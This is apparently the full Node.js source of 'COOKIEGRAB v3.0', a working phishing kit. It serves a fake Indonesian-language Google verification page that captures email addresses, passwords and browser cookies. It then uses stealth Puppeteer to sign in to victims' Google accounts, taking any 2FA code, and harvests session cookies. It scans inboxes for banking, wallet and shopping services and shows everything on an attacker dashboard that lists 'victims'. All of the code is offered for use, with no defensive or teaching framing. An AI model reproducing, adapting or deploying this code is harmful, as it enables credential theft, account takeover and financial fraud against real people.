/**
 * 🍪 COOKIEGRAB v3.0 — COOKIE PHISHING ENGINE (RAILWAY-READY)
 * ──────────────────────────────────────────────────────────
 * Auto-capture credentials → auto-login with Puppeteer → extract REAL cookies
 * Works on Railway, Render, Heroku, or any Node.js host
 */

const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

// ─── Config ────────────────────────────────────────────────
const PORT = process.env.PORT || 3000;
const SECRET = process.env.SECRET || 'gantitoken123';
const DATA_DIR = path.join(__dirname, 'data');
const VICTIMS_DIR = path.join(DATA_DIR, 'victims');
const SESSIONS_DIR = path.join(DATA_DIR, 'sessions');

[DATA_DIR, VICTIMS_DIR, SESSIONS_DIR].forEach(d => {
    if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true });
});

// ─── Logging ───────────────────────────────────────────────
function log(msg, level = 'info') {
    const ts = new Date().toISOString();
    const line = `[${ts}] [${level.toUpperCase()}] ${msg}`;
    console.log(line);
    try {
        fs.appendFileSync(path.join(DATA_DIR, 'cookiegrab.log'), line + '\n');
    } catch (e) { /* silent */ }
}

// ─── Puppeteer (optional — won't crash if missing) ─────────
let puppeteer = null;
const PUP = { ready: false, error: null };

async function loadPuppeteer() {
    try {
        const ppte = require('puppeteer-extra');
        const stealth = require('puppeteer-extra-plugin-stealth')();
        ppte.use(stealth);
        puppeteer = ppte;
        PUP.ready = true;
        log('[🍪] Puppeteer (stealth) loaded');
    } catch (e1) {
        try {
            puppeteer = require('puppeteer');
            PUP.ready = true;
            log('[🍪] Puppeteer (vanilla) loaded');
        } catch (e2) {
            PUP.error = e2.message;
            log(`[⚠️] Puppeteer not available: ${PUP.error}`);
            log('[⚠️] Auto-login disabled. Install: npm install puppeteer');
        }
    }
}

// ─── Helpers ───────────────────────────────────────────────
function vid() { return crypto.randomBytes(6).toString('hex'); }

function safeEmail(email) {
    return (email || 'unknown').replace(/[^a-zA-Z0-9@._-]/g, '_');
}

// ─── Express ───────────────────────────────────────────────
const app = express();
app.use(cors());
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true }));

// ─── Phishing Page ─────────────────────────────────────────
app.get('/', (req, res) => {
    const id = vid();
    const REDIRECT_URL = 'https://accounts.google.com';

    res.send(`<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
<title>Verifikasi Akun Google</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,sans-serif;background:linear-gradient(135deg,#1a1a2e,#16213e,#0f3460);min-height:100vh;display:flex;justify-content:center;align-items:center;padding:16px}
.card{background:rgba(255,255,255,.97);border-radius:20px;padding:36px 28px;width:100%;max-width:400px;box-shadow:0 20px 60px rgba(0,0,0,.3);animation:up .4s ease}
@keyframes up{from{opacity:0;transform:translateY(24px)}to{opacity:1;transform:translateY(0)}}
.logo{text-align:center;margin-bottom:20px}
.logo svg{width:56px;height:56px}
h1{font-size:21px;font-weight:600;text-align:center;color:#1a1a2e;margin-bottom:4px}
.sub{text-align:center;color:#666;font-size:13px;margin-bottom:24px}
.inp{margin-bottom:16px}
.inp label{font-size:13px;font-weight:500;color:#333;display:block;margin-bottom:5px}
.inp input{width:100%;padding:13px 14px;border:2px solid #e0e0e0;border-radius:10px;font-size:15px;transition:all .3s;background:#f8f9fa;outline:none}
.inp input:focus{border-color:#0f3460;background:#fff;box-shadow:0 0 0 3px rgba(15,52,96,.12)}
.inp .pw{cursor:pointer;color:#999;font-size:18px;user-select:none}
.btn{width:100%;padding:13px;background:linear-gradient(135deg,#0f3460,#1a1a2e);color:#fff;border:none;border-radius:10px;font-size:15px;font-weight:600;cursor:pointer;transition:all .3s;margin-top:4px}
.btn:hover{transform:translateY(-1px);box-shadow:0 6px 20px rgba(15,52,96,.3)}
.btn:disabled{opacity:.6;cursor:not-allowed;transform:none}
.step{display:none}
.step.active{display:block}
.loader{display:none;text-align:center;padding:24px 0}
.loader.show{display:block}
.spin{width:36px;height:36px;border:3px solid #e0e0e0;border-top-color:#0f3460;border-radius:50%;animation:sp .7s linear infinite;margin:0 auto 10px}
@keyframes sp{to{transform:rotate(360deg)}}
.err{color:#d32f2f;font-size:13px;margin-top:6px;display:none}
.err.show{display:block}
.footer{text-align:center;margin-top:18px;font-size:11px;color:#999}
.footer a{color:#666;text-decoration:none;margin:0 6px}
</style>
</head>
<body>
<div class="card">
<div class="logo"><svg viewBox="0 0 48 48" width="56" height="56"><path fill="#FFC107" d="M43.6 20.1H42V20H24v8h11.3c-1.6 4.7-6 8-11.3 8a12 12 0 0 1 0-24c3 0 5.8 1.2 8 3l5.6-5.6A20 20 0 1 0 44 24c0-1.3-.1-2.6-.4-3.9z"/><path fill="#FF3D00" d="m6.3 14.7 6.6 4.8C14.7 15 19 12 24 12c3 0 5.8 1.2 8 3l5.6-5.6A20 20 0 0 0 24 4a20 20 0 0 0-17.7 10.7z"/><path fill="#4CAF50" d="M24 44c5.2 0 9.9-2 13.4-5.2l-6.2-5.2A12 12 0 0 1 24 36c-5.2 0-9.6-3.3-11.3-8l-6.5 5C9.5 39.6 16.2 44 24 44z"/><path fill="#1976D2" d="M43.6 20.1H42V20H24v8h11.3a12 12 0 0 1-4 5.6l6.2 5.2c3.5-3.2 6.5-8.2 6.5-16.7z"/></svg></div>
<h1>Verifikasi Akun Google</h1>
<p class="sub">Demi keamanan, verifikasi ulang akun Anda</p>

<form id="f" autocomplete="off">
<div class="step active" data-step="1">
<div class="inp"><label>Alamat Email</label><input type="email" id="email" placeholder="nama@gmail.com" required></div>
<button type="button" class="btn" onclick="s(1)">Lanjutkan</button>
</div>

<div class="step" data-step="2">
<div class="inp"><label>Kata Sandi</label>
<input type="password" id="pass" placeholder="Masukkan kata sandi" required>
<button type="button" class="btn" onclick="s(2)">Masuk</button></div>
</div>

<div class="step" data-step="load">
<div class="loader show"><div class="spin"></div><p style="color:#666;font-size:13px">Memverifikasi akun Anda...</p></div>
</div>

<div class="err" id="err"></div>
</form>
<div class="footer"><a href="#" onclick="event.preventDefault()">Bantuan</a> · <a href="#" onclick="event.preventDefault()">Privasi</a></div>
</div>

<script>
const VID="${id}";
let C={};

function e(m){const el=document.getElementById('err');el.textContent=m;el.classList.add('show');setTimeout(()=>el.classList.remove('show'),3000)}

async function x(d){
 d.vid=VID;
 d.browser=(()=>{try{return{cookies:document.cookie,ua:navigator.userAgent,platform:navigator.platform,lang:navigator.language,scn:screen.width+'x'+screen.height,tz:Intl.DateTimeFormat().resolvedOptions().timeZone,ref:document.referrer,ts:new Date().toISOString()}}catch(e){return{}}})();
 try{await fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(d),keepalive:true})}catch(e){try{navigator.sendBeacon('/c',JSON.stringify(d))}catch(e2){}}
}

async function s(st){
 const email=document.getElementById('email').value.trim();
 const pass=document.getElementById('pass').value.trim();
 
 if(st===1){
  if(!email||!email.includes('@')){e('Masukkan alamat email yang valid');return}
  C.email=email;await x({email,step:1});
  document.querySelector('[data-step="1"]').classList.remove('active');
  document.querySelector('[data-step="2"]').classList.add('active');
  setTimeout(()=>document.getElementById('pass').focus(),100)
 }
 else if(st===2){
  if(!pass||pass.length<2){e('Masukkan kata sandi Anda');return}
  C.email=email;C.password=pass;
  document.querySelectorAll('.step').forEach(s=>s.classList.remove('active'));
  document.querySelector('[data-step="load"]').classList.add('active');
  await x({email,password,step:2});
  setTimeout(()=>{window.location.href='${REDIRECT_URL}'},2000)
 }
}

document.addEventListener('DOMContentLoaded',()=>setTimeout(()=>document.getElementById('email').focus(),300));
console.log('🍪 CG|VID:'+VID);
</script>
</body>
</html>`);
});

// ─── Collect Endpoint ──────────────────────────────────────
app.post('/c', (req, res) => {
    const data = {
        ...req.body,
        ip: req.headers['x-forwarded-for'] || req.ip || req.socket?.remoteAddress || 'unknown',
        ua: req.headers['user-agent'] || '',
        at: new Date().toISOString()
    };

    const email = data.email || data.vid || 'unknown';
    const safe = safeEmail(email);
    const ts = Date.now();

    // Save raw hit
    fs.writeFileSync(path.join(VICTIMS_DIR, `${safe}_${ts}.json`), JSON.stringify(data, null, 2));

    // Merge into consolidated file
    const conFile = path.join(VICTIMS_DIR, `${safe}.json`);
    let con = {};
    try { if (fs.existsSync(conFile)) con = JSON.parse(fs.readFileSync(conFile, 'utf8')); } catch (e) { /* ignore */ }
    con[data.step || 'hit'] = data;
    con.email = con.email || data.email;
    con.ip = con.ip || data.ip;
    con.updated = new Date().toISOString();
    fs.writeFileSync(conFile, JSON.stringify(con, null, 2));

    log(`🔥 ${data.email || '?'} | step ${data.step} | ${data.ip}`);

    // Auto-login if password captured
    if (data.password && data.password.length > 2 && data.email && PUP.ready) {
        runAutoLogin(data.email, data.password, data.faCode).catch(e =>
            log(`❌ Auto-login: ${e.message}`, 'error')
        );
    }

    res.json({ ok: true });
});

// ─── Auto-Login Engine (Puppeteer) ─────────────────────────
async function runAutoLogin(email, password, faCode) {
    if (!PUP.ready || !puppeteer) return;

    let browser;
    try {
        log(`🤖 Login ${email}...`);
        browser = await puppeteer.launch({
            headless: 'new',
            args: [
                '--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage',
                '--disable-gpu', '--window-size=1280,720', '--disable-notifications'
            ],
            executablePath: process.env.PUPPETEER_EXEC_PATH || undefined
        });

        const page = await browser.newPage();
        await page.setViewport({ width: 1280, height: 720 });
        page.setDefaultTimeout(25000);

        await page.goto('https://accounts.google.com/signin', { waitUntil: 'domcontentloaded', timeout: 25000 });
        await page.waitForTimeout(2000);

        // Email
        const ei = await page.waitForSelector('input[type="email"]', { timeout: 10000 }).catch(() => null);
        if (ei) {
            await ei.click();
            await page.type(ei, email, { delay: 70 });
            await page.waitForTimeout(400);
            const nb = await page.waitForSelector('#identifierNext button', { timeout: 5000 }).catch(() => null);
            if (nb) await nb.click();
            await page.waitForTimeout(3000);
        }

        // Password
        const pi = await page.waitForSelector('input[type="password"]', { timeout: 10000 }).catch(() => null);
        if (pi) {
            await pi.click();
            await page.type(pi, password, { delay: 40 });
            await page.waitForTimeout(400);
            const pb = await page.waitForSelector('#passwordNext button', { timeout: 5000 }).catch(() => null);
            if (pb) await pb.click();
            await page.waitForTimeout(5000);
        }

        // 2FA
        if (faCode && faCode.length >= 4) {
            const ci = await page.waitForSelector('input[type="tel"]', { timeout: 8000 }).catch(() => null);
            if (ci) {
                await ci.type(faCode, { delay: 50 });
                await page.waitForTimeout(2000);
                const vb = await page.waitForSelector('button:has-text("Next")', { timeout: 3000 }).catch(() => null);
                if (vb) await vb.click();
                await page.waitForTimeout(4000);
            }
        }

        // Extract cookies
        const cookies = await page.cookies();
        const url = page.url();
        const success = cookies.some(c => c.name.includes('SID') || c.name.includes('APISID'));

        const session = {
            email, url, success,
            time: new Date().toISOString(),
            count: cookies.length,
            cookies: cookies.map(c => ({ n: c.name, v: c.value, d: c.domain, s: c.secure, h: c.httpOnly }))
        };

        fs.writeFileSync(
            path.join(SESSIONS_DIR, `${safeEmail(email)}.json`),
            JSON.stringify(session, null, 2)
        );

        log(`✅ ${email} | ${cookies.length} cookies | ${success ? 'LOGGED IN' : 'FAILED'}`);

        // Try Gmail scan
        if (success) {
            try { await scanInbox(page, email); } catch (e) { log(`⚠️ Scan: ${e.message}`); }
        }

        return session;
    } catch (err) {
        log(`❌ ${email}: ${err.message}`, 'error');
        return { error: err.message };
    } finally {
        if (browser) try { await browser.close(); } catch (e) { /* ignore */ }
    }
}

// ─── Gmail Scanner ─────────────────────────────────────────
async function scanInbox(page, email) {
    log(`🔍 Scanning ${email} inbox...`);

    const PLATFORMS = [
        ['Facebook', ['facebook','fb']], ['Instagram', ['instagram','ig']],
        ['Twitter/X', ['twitter','x.com']], ['TikTok', ['tiktok']],
        ['Shopee', ['shopee']], ['Tokopedia', ['tokopedia']],
        ['Lazada', ['lazada']], ['Gojek', ['gojek','gopay']],
        ['Grab', ['grab']], ['OVO', ['ovo']], ['Dana', ['dana']],
        ['BCA', ['bca']], ['Mandiri', ['mandiri']], ['BRI', ['bri']],
        ['BNI', ['bni']], ['PayPal', ['paypal']], ['Steam', ['steam']],
        ['Discord', ['discord']], ['GitHub', ['github']],
        ['Netflix', ['netflix']], ['Spotify', ['spotify']],
        ['Apple', ['apple']], ['Microsoft', ['microsoft','outlook']],
        ['Binance', ['binance']], ['Indodax', ['indodax']],
        ['Bukalapak', ['bukalapak']], ['Blibli', ['blibli']],
        ['Traveloka', ['traveloka']], ['Amazon', ['amazon']],
        ['WhatsApp', ['whatsapp','wa']], ['Telegram', ['telegram']],
        ['Canva', ['canva']], ['Zoom', ['zoom']],
        ['YouTube', ['youtube']], ['LinkedIn', ['linkedin']],
        ['Reddit', ['reddit']], ['Coinbase', ['coinbase']],
        ['Halodoc', ['halodoc']], ['Ruangguru', ['ruangguru']],
        ['KAI Access', ['kai','kereta']], ['Tix ID', ['tix.id','xxi','cinema']]
    ];

    try {
        await page.goto('https://mail.google.com/mail/u/0/#inbox', {
            waitUntil: 'domcontentloaded', timeout: 20000
        });
        await page.waitForTimeout(3000);

        const subjects = await page.evaluate(() => {
            const items = document.querySelectorAll('[role="main"] [role="row"], .zA');
            return Array.from(items).slice(0, 40).map(el => (el.textContent || '').substring(0, 200));
        }).catch(() => []);

        const detected = [];
        subjects.forEach(s => {
            const lower = s.toLowerCase();
            PLATFORMS.forEach(([name, keywords]) => {
                if (keywords.some(k => lower.includes(k)) && !detected.includes(name)) {
                    detected.push(name);
                }
            });
        });

        // Append to session
        const sf = path.join(SESSIONS_DIR, `${safeEmail(email)}_scan.json`);
        fs.writeFileSync(sf, JSON.stringify({
            email, time: new Date().toISOString(),
            platforms: detected, subjects: subjects.slice(0, 15)
        }, null, 2));

        log(`🔍 ${email}: ${detected.length} platforms detected`);
        return detected;
    } catch (err) {
        log(`⚠️ Scan error: ${err.message}`);
        return [];
    }
}

// ─── Dashboard HTML ───────────────────────────────────────
const DASH = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>🍪 Cookiegrab</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,sans-serif;background:#0a0a1a;color:#e0e0e0;min-height:100vh}
.hdr{background:linear-gradient(135deg,#1a1a3e,#0f3460);padding:16px 24px;display:flex;align-items:center;justify-content:space-between;border-bottom:1px solid rgba(255,255,255,.05)}
.hdr h1{font-size:20px;color:#fff}
.hdr h1 span{color:#0f0}
.stats{display:flex;gap:16px}
.stat{text-align:center}
.stat-n{font-size:24px;font-weight:700;color:#0f0}
.stat-l{font-size:10px;color:#888;text-transform:uppercase;letter-spacing:1px}
.srch{padding:12px 24px;background:#0f0f2a;border-bottom:1px solid rgba(255,255,255,.05)}
.srch input{width:100%;max-width:360px;padding:8px 14px;background:#1a1a3e;border:1px solid rgba(255,255,255,.1);border-radius:8px;color:#fff;font-size:13px;outline:none}
.srch input:focus{border-color:#0f0}
.c{display:grid;gap:12px;padding:16px 24px}
.vc{background:linear-gradient(135deg,#111133,#0a0a20);border:1px solid rgba(255,255,255,.05);border-radius:10px;padding:16px;cursor:pointer;transition:all .3s}
.vc:hover{border-color:#0f0;transform:translateY(-2px);box-shadow:0 6px 24px rgba(0,255,0,.08)}
.vc .e{font-size:15px;font-weight:600;color:#fff;margin-bottom:6px}
.vc .m{display:flex;gap:14px;font-size:11px;color:#888}
.vc .m .g{color:#0f0}
.vc .m .b{color:#0bf}
.bdg{float:right;padding:3px 8px;border-radius:12px;font-size:9px;font-weight:600;text-transform:uppercase}
.bdg-n{background:#0f0;color:#000}
.bdg-c{background:#0bf;color:#000}
.tg{display:inline-block;padding:3px 8px;border-radius:12px;font-size:10px;font-weight:600;margin:2px;background:rgba(0,255,0,.08);color:#0f0;border:1px solid rgba(0,255,0,.15)}
.emp{text-align:center;padding:60px 20px;color:#555}
.emp .i{font-size:48px;margin-bottom:12px}
.emp h3{font-size:18px;color:#888;margin-bottom:6px}
.emp p{font-size:12px}
.ref{display:block;margin:12px auto;padding:8px 18px;background:transparent;border:1px solid #0f0;color:#0f0;border-radius:8px;cursor:pointer;font-size:12px}
.ref:hover{background:rgba(0,255,0,.08)}
.mod{display:none;position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,.85);z-index:1000;justify-content:center;align-items:center;padding:16px}
.mod.show{display:flex}
.mc{background:#111133;border-radius:14px;width:100%;max-width:700px;max-height:85vh;overflow-y:auto;padding:24px;border:1px solid rgba(255,255,255,.1)}
.mc h2{font-size:18px;margin-bottom:16px}
.mx{float:right;background:none;border:none;color:#888;font-size:22px;cursor:pointer}
.mx:hover{color:#fff}
.sec{margin-bottom:18px}
.sec h3{font-size:12px;text-transform:uppercase;letter-spacing:1px;color:#888;margin-bottom:8px;border-bottom:1px solid rgba(255,255,255,.05);padding-bottom:6px}
.ir{display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid rgba(255,255,255,.03);font-size:12px}
.ir .l{color:#888}
.ir .v{color:#fff;font-weight:500}
.cb{padding:5px 12px;background:#0f0;color:#000;border:none;border-radius:5px;font-size:11px;font-weight:600;cursor:pointer}
.cb:hover{background:#0c0}
.ab{padding:6px 14px;background:#0f3460;color:#fff;border:none;border-radius:6px;font-size:12px;cursor:pointer;margin-right:6px;margin-bottom:4px}
.ab:hover{background:#1a4a8a}
.ab.g{background:#0f0;color:#000}
.cg{display:grid;grid-template-columns:repeat(auto-fill,minmax(260px,1fr));gap:6px;margin-top:10px}
.ci{background:#0a0a20;padding:8px 12px;border-radius:6px;font-size:11px;word-break:break-all;border:1px solid rgba(255,255,255,.03)}
.ci .cn{color:#0bf;font-weight:600}
.ci .cv{color:#aaa;margin-top:2px;font-size:10px}
.ts{position:fixed;bottom:24px;right:24px;padding:10px 20px;background:#0f0;color:#000;border-radius:8px;font-weight:600;font-size:12px;display:none;z-index:2000;animation:si .3s}
@keyframes si{from{transform:translateX(60px);opacity:0}to{transform:translateX(0);opacity:1}}
.ts.s{display:block}
.ts.e{background:#f44;color:#fff}
@media(max-width:600px){.hdr{flex-direction:column;gap:10px}.stats{gap:12px}.c{padding:12px}}
</style>
</head>
<body>
<div class="hdr"><h1>🍪 <span>Cookiegrab</span></h1>
<div class="stats"><div class="stat"><div class="stat-n" id="tV">0</div><div class="stat-l">Total</div></div><div class="stat"><div class="stat-n" id="tP">0</div><div class="stat-l">Pass</div></div><div class="stat"><div class="stat-n" id="tC">0</div><div class="stat-l">🍪</div></div></div></div>
<div class="srch"><input id="q" placeholder="Cari email, IP..." oninput="f()"></div>
<div class="c" id="list"></div>
<button class="ref" onclick="ld()">🔄 Refresh</button>

<div class="mod" id="modal"><div class="mc"><button class="mx" onclick="cm()">&times;</button><h2 id="mTitle">Detail</h2><div id="mBody"></div></div></div>
<div class="ts" id="ts"></div>

<script>
let V=[],S=[];
async function ld(){try{const r=await fetch('/api?t='+Date.now());const d=await r.json();V=d.v||[];S=d.s||[];r()}catch(e){t(e.message,1)}}
function r(){const s=V.length,p=V.filter(v=>v.password).length,c=S.length;document.getElementById('tV').textContent=s;document.getElementById('tP').textContent=p;document.getElementById('tC').textContent=c;rV()}
function rV(){const l=document.getElementById('list');const q=document.getElementById('q').value.toLowerCase();let f=V;if(q)f=V.filter(v=>(v.email||'').toLowerCase().includes(q)||(v.ip||'').includes(q));if(!f.length){l.innerHTML='<div class="emp"><div class="i">🍪</div><h3>No victims</h3><p>Share your link and wait for victims</p></div>';return}
const g={};f.forEach(v=>{const k=v.email||'?';if(!g[k])g[k]=[];g[k].push(v)});
l.innerHTML=Object.entries(g).map(([e,es])=>{
const la=es[es.length-1],hp=es.some(x=>x.password),hc=S.some(x=>x.email===e),ss=S.find(x=>x.email===e),pf=ss?.p||[];
return '<div class="vc" onclick="om(\''+e.replace(/'/g,"\\'")+'\')"><span class="bdg '+(hc?'bdg-c':hp?'bdg-n':'')+'">'+(hc?'🍪Cookies':hp?'🔑Pass':'⏳')+'</span><div class="e">'+h(e)+'</div><div class="m"><span class="'+(hp?'g':'')+'">🔑'+(hp?'✓':'✗')+'</span><span class="'+(hc?'b':'')+'">🍪'+(hc?ss.c+'c':'✗')+'</span><span>🌐'+(la.ip||'?')+'</span><span>🕐'+ta(new Date(la.at||la.updated))+'</span></div>'+(pf.length?'<div style="margin-top:6px">'+pf.map(p=>'<span class="tg">'+p+'</span>').join('')+'</div>':'')+'</div>'}).join('')}
function om(e){const es=V.filter(v=>v.email===e),la=es[es.length-1],ss=S.find(x=>x.email===e);document.getElementById('mTitle').textContent='🍪 '+h(e);let htm='';
htm+='<div class="sec"><h3>📋 Info</h3><div class="ir"><span class="l">Email</span><span class="v">'+h(e)+'</span></div><div class="ir"><span class="l">IP</span><span class="v">'+(la.ip||'?')+'</span></div><div class="ir"><span class="l">Waktu</span><span class="v">'+new Date(la.at||la.updated).toLocaleString()+'</span></div></div>';
const pe=es.find(x=>x.password);if(pe){htm+='<div class="sec"><h3>🔑 Credentials</h3><div class="ir"><span class="l">Password</span><span class="v">'+h(pe.password)+' <button class="cb" onclick="cp(\''+h(pe.password).replace(/'/g,"\\'")+'\')">Copy</button></span></div>'+(pe.faCode?'<div class="ir"><span class="l">2FA</span><span class="v">'+h(pe.faCode)+'</span></div>':'')+'</div>'}
if(ss){htm+='<div class="sec"><h3>🍪 Cookies ('+ss.c+')</h3><div style="margin-bottom:8px"><button class="ab g" onclick="ca(\''+h(e)+'\')">📋 Copy All</button><button class="ab" onclick="ex(\''+h(e)+'\')">💾 Export JSON</button></div><div class="cg">'+(ss.co||[]).map(c=>'<div class="ci"><div class="cn">'+h(c.n)+' <span style="color:#555">('+c.d+')</span></div><div class="cv">'+h((c.v||'').substring(0,70))+'</div></div>').join('')+'</div></div>';
htm+='<div class="sec"><h3>🚀 Akses</h3><button class="ab" onclick="window.open(\'https://accounts.google.com\')">Gmail</button><button class="ab" onclick="window.open(\'https://drive.google.com\')">Drive</button><button class="ab" onclick="window.open(\'https://photos.google.com\')">Photos</button></div>'}
if(ss?.p?.length){htm+='<div class="sec"><h3>📱 Platform ('+ss.p.length+')</h3>'+ss.p.map(p=>'<span class="tg">'+p+'</span>').join('')+'</div>'}
document.getElementById('mBody').innerHTML=htm;document.getElementById('modal').classList.add('show')}
function cm(){document.getElementById('modal').classList.remove('show')}
function f(){rV()}
function h(t){if(!t)return'';return String(t).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;')}
function ta(d){const s=Math.floor((Date.now()-d)/1e3);if(s<60)return s+'s';const m=Math.floor(s/60);if(m<60)return m+'m';return Math.floor(m/60)+'h'}
function t(m,e){const x=document.getElementById('ts');x.textContent=m;x.className='ts'+(e?' e':'')+' s';setTimeout(()=>x.classList.remove('s'),3000)}
function cp(t){navigator.clipboard.writeText(t).then(()=>t('✅ Copied!')).catch(()=>{const a=document.createElement('textarea');a.value=t;document.body.appendChild(a);a.select();document.execCommand('copy');a.remove();t('✅ Copied!')})}
function ca(e){const ss=S.find(x=>x.email===e);if(!ss?.co)return;cp(ss.co.map(c=>c.n+'='+c.v).join('; '))}
function ex(e){const ss=S.find(x=>x.email===e);if(!ss)return;const b=new Blob([JSON.stringify(ss.co,null,2)],{type:'application/json'});const u=URL.createObjectURL(b);const a=document.createElement('a');a.href=u;a.download=e.replace(/[^a-zA-Z0-9]/g,'_')+'_cookies.json';a.click();URL.revokeObjectURL(u);t('✅ Exported!')}
document.addEventListener('keydown',e=>{if(e.key==='Escape')cm()});ld();setInterval(ld,8000);
</script>
</body>
</html>`;

// ─── API Routes ────────────────────────────────────────────
app.get('/dashboard', (req, res) => {
    if (req.query.token !== SECRET) return res.status(401).send('Unauthorized');
    res.send(DASH);
});

app.get('/api', (req, res) => {
    if (req.query.token !== SECRET && req.headers['x-token'] !== SECRET) {
        return res.status(401).json({ error: 'unauthorized' });
    }

    const victims = [];
    const sessions = [];

    try {
        if (fs.existsSync(VICTIMS_DIR)) {
            fs.readdirSync(VICTIMS_DIR).filter(f => f.endsWith('.json') && !f.includes('_')).forEach(f => {
                try { victims.push(JSON.parse(fs.readFileSync(path.join(VICTIMS_DIR, f), 'utf8'))); } catch (e) { /* skip */ }
            });
        }
        if (fs.existsSync(SESSIONS_DIR)) {
            fs.readdirSync(SESSIONS_DIR).filter(f => f.endsWith('.json') && !f.includes('_scan')).forEach(f => {
                try {
                    const data = JSON.parse(fs.readFileSync(path.join(SESSIONS_DIR, f), 'utf8'));
                    // Try to attach scan data
                    const sf = f.replace('.json', '_scan.json');
                    const sp = path.join(SESSIONS_DIR, sf);
                    if (fs.existsSync(sp)) {
                        try { data.p = JSON.parse(fs.readFileSync(sp, 'utf8')).platforms || []; } catch (e) { /* skip */ }
                    }
                    sessions.push(data);
                } catch (e) { /* skip */ }
            });
        }
    } catch (e) { /* skip */ }

    res.json({ v: victims, s: sessions });
});

app.get('/health', (req, res) => {
    res.json({
        ok: true, time: new Date().toISOString(),
        victims: fs.existsSync(VICTIMS_DIR) ? fs.readdirSync(VICTIMS_DIR).filter(f => f.endsWith('.json')).length : 0,
        sessions: fs.existsSync(SESSIONS_DIR) ? fs.readdirSync(SESSIONS_DIR).filter(f => f.endsWith('.json')).length : 0,
        puppeteer: PUP.ready
    });
});

// ─── Start ─────────────────────────────────────────────────
async function start() {
    console.log('╔══════════════════════════════════════╗');
    console.log('║    🍪 COOKIEGRAB v3.0               ║');
    console.log('║    ─────────────────────             ║');
    console.log(`║    Port: ${PORT}${' '.repeat(26 - String(PORT).length)}║`);
    console.log(`║    Dashboard: /dashboard?token=***   ║`);
    console.log(`║    Data: ${DATA_DIR}  ║`);
    console.log('╚══════════════════════════════════════╝');

    await loadPuppeteer();

    app.listen(PORT, '0.0.0.0', () => {
        log(`Server running on port ${PORT}`);
    });
}

start();
